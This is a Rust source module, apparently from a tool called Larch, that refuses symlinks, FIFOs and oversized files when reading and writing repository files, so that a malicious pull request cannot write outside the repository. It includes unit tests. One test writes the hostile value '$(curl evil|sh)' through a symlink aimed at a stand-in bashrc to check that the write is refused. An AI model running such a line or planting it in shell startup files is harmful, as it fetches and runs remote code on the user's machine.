//! Files that come from the repository: proposals and flows. A pull request from a stranger can add them, so a symbolic
//! link (to a file or a folder outside the repository), a FIFO or a device, and a very large file are refused. A
//! symbolic link would let a command read or write outside the repository: for example, a note appended to
//! `notes.jsonl` would go into `~/.bashrc`.

use larch_core::Error;
use std::fs::{File, OpenOptions};
use std::io::{Read, Write};
use std::path::{Component, Path, PathBuf};

/// The largest file that is read: proposals and flows are a few KiB.
pub const MAX: u64 = 4 << 20;

/// An error when `path` is a symbolic link. A path that does not exist is no error.
pub fn no_link(path: &Path) -> Result<(), Error> {
    match std::fs::symlink_metadata(path) {
        Ok(meta) if meta.file_type().is_symlink() => Err(format!("{} is a symbolic link", path.display()).into()),
        _ => Ok(()),
    }
}

/// An error when the way to the folder `dir` goes through a symbolic link inside a git working tree: a pull request
/// can add such a link (for example `.larch` or `.larch/proposals` to the home folder), to make a command read or
/// write outside the repository. A link outside every working tree, such as `/tmp` on macOS, is the user's own, and is
/// followed.
///
/// It follows the path one part at a time, as the system does: a trailing `/`, `.`, `..` after a link, or another
/// case of a name on a file system that ignores case cannot hide a link. A folder that is not there is no error.
pub fn check_folder(dir: &Path) -> Result<(), Error> {
    let absolute = if dir.is_absolute() { dir.to_path_buf() } else { std::env::current_dir()?.join(dir) };
    let mut real = PathBuf::new();
    for part in absolute.components() {
        match part {
            Component::CurDir => {}
            Component::ParentDir => {
                real.pop();
            }
            Component::Normal(name) => {
                real.push(name);
                if !std::fs::symlink_metadata(&real).is_ok_and(|m| m.file_type().is_symlink()) {
                    continue;
                }
                if in_work_tree(&real) {
                    return Err(format!(
                        "{} is a symbolic link in a git working tree: Larch does not follow it, because a pull request \
                         can add one",
                        real.display()
                    )
                    .into());
                }
                match std::fs::canonicalize(&real) {
                    Ok(target) => real = target,
                    Err(_) => return Ok(()),
                }
            }
            Component::RootDir | Component::Prefix(_) => real.push(part.as_os_str()),
        }
    }
    Ok(())
}

/// True when a folder above `path` holds `.git`: `path` is in a working tree.
fn in_work_tree(path: &Path) -> bool {
    path.ancestors().skip(1).any(|folder| folder.join(".git").exists())
}

/// True when `path` exists, as a file, a folder or a link (a link is not followed).
pub fn exists(path: &Path) -> bool {
    std::fs::symlink_metadata(path).is_ok()
}

/// The bytes of a regular file that is not a link, and at most [`MAX`] bytes.
pub fn read(path: &Path) -> Result<Vec<u8>, Error> {
    let file = open(path, OpenOptions::new().read(true))?;
    let mut bytes = Vec::new();
    file.take(MAX + 1).read_to_end(&mut bytes)?;
    if bytes.len() as u64 > MAX {
        return Err(format!("{} is larger than {} MiB", path.display(), MAX >> 20).into());
    }
    Ok(bytes)
}

/// The text of a regular file that is not a link, and at most [`MAX`] bytes.
pub fn read_text(path: &Path) -> Result<String, Error> {
    String::from_utf8(read(path)?).map_err(|_| format!("{} is not UTF-8", path.display()).into())
}

/// Appends `line` and a line end to a regular file that is not a link. Makes the file when there is none.
pub fn append_line(path: &Path, line: &str) -> Result<(), Error> {
    let mut file = open(path, OpenOptions::new().create(true).append(true))?;
    writeln!(file, "{line}")?;
    Ok(())
}

/// Writes a new file that is not there yet. A link with the same name is not followed: it is an error.
pub fn create_new(path: &Path, content: &[u8]) -> Result<(), Error> {
    let mut file = OpenOptions::new().write(true).create_new(true).open(path)?;
    file.write_all(content)?;
    Ok(())
}

/// Opens `path` with `options`, never through a symbolic link, and only when it is a regular file. On Unix the open
/// itself refuses the link (O_NOFOLLOW) and does not wait for a FIFO (O_NONBLOCK); the check after the open is on the
/// file that is open, so a change between a check and the open cannot pass.
fn open(path: &Path, options: &mut OpenOptions) -> Result<File, Error> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.custom_flags(libc::O_NOFOLLOW | libc::O_NONBLOCK);
    }
    #[cfg(not(unix))]
    no_link(path)?;
    let file = options.open(path).map_err(|e| -> Error {
        #[cfg(unix)]
        if e.raw_os_error() == Some(libc::ELOOP) {
            return format!("{} is a symbolic link", path.display()).into();
        }
        e.into()
    })?;
    if !file.metadata()?.is_file() {
        return Err(format!("{} is not a regular file", path.display()).into());
    }
    Ok(file)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[cfg(unix)]
    #[test]
    fn a_link_in_a_working_tree_is_refused_in_any_form_of_the_path() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let home = dir.path().join("home");
        std::fs::create_dir_all(home.join("proposals")).expect("a folder");
        let repo = dir.path().join("repo");
        std::fs::create_dir_all(repo.join(".git")).expect("a repo");
        std::fs::create_dir_all(repo.join("plans")).expect("a folder");
        std::os::unix::fs::symlink(&home, repo.join(".larch")).expect("a link");
        std::os::unix::fs::symlink(&home, repo.join("plans/linked")).expect("a link");
        let r = repo.display();
        for path in [
            format!("{r}/.larch/proposals"),
            format!("{r}/.larch/proposals/"),
            format!("{r}/./.larch/proposals/."),
            format!("{r}/plans/../.larch/proposals"),
            format!("{r}/plans/linked"),
            format!("{r}/plans/linked/../proposals"),
        ] {
            let err = check_folder(Path::new(&path)).expect_err(&path);
            assert!(err.to_string().contains("because a pull request can add one"), "{path}: {err}");
        }
        // A file system that ignores case (the default on macOS) opens .larch as .LARCH.
        if repo.join(".LARCH").exists() {
            assert!(check_folder(&repo.join(".LARCH/proposals")).is_err(), "another case of the name");
        }
        // No link on the way, or a link outside every working tree (as /tmp on macOS), or no folder at all.
        let outside = dir.path().join("outside");
        std::os::unix::fs::symlink(&home, &outside).expect("a link");
        for path in [repo.join("plans"), outside.join("proposals"), outside, repo.join("none/proposals")] {
            assert!(check_folder(&path).is_ok(), "{}", path.display());
        }
    }

    #[test]
    fn a_regular_file_is_read_and_appended_to() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let file = dir.path().join("notes.jsonl");
        append_line(&file, "one").expect("a new file");
        append_line(&file, "two").expect("an append");
        assert_eq!(read_text(&file).expect("the text"), "one\ntwo\n");
    }

    #[cfg(unix)]
    #[test]
    fn a_link_is_neither_read_nor_written() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let target = dir.path().join("bashrc");
        std::fs::write(&target, "export A=1\n").expect("the target");
        let link = dir.path().join("notes.jsonl");
        std::os::unix::fs::symlink(&target, &link).expect("a link");
        let err = append_line(&link, "$(curl evil|sh)").expect_err("no write through a link");
        assert!(err.to_string().ends_with("notes.jsonl is a symbolic link"), "{err}");
        assert_eq!(std::fs::read_to_string(&target).expect("the target"), "export A=1\n", "the target is the same");
        assert!(read(&link).is_err(), "no read through a link");
        assert!(no_link(&link).is_err());
        assert!(no_link(&target).is_ok() && no_link(&dir.path().join("none")).is_ok());
        assert!(create_new(&link, b"x").is_err(), "create_new does not follow a link");
    }

    #[cfg(unix)]
    #[test]
    fn a_fifo_and_a_large_file_are_refused_without_waiting() {
        let dir = tempfile::tempdir().expect("a temp folder");
        let fifo = dir.path().join("flow.json");
        let status = std::process::Command::new("mkfifo").arg(&fifo).status().expect("mkfifo runs");
        assert!(status.success());
        let err = read(&fifo).expect_err("a FIFO");
        assert!(err.to_string().ends_with("flow.json is not a regular file"), "{err}");
        let large = dir.path().join("large.json");
        std::fs::write(&large, vec![b' '; (MAX + 1) as usize]).expect("a large file");
        assert!(read(&large).expect_err("too large").to_string().contains("is larger than 4 MiB"));
    }
}
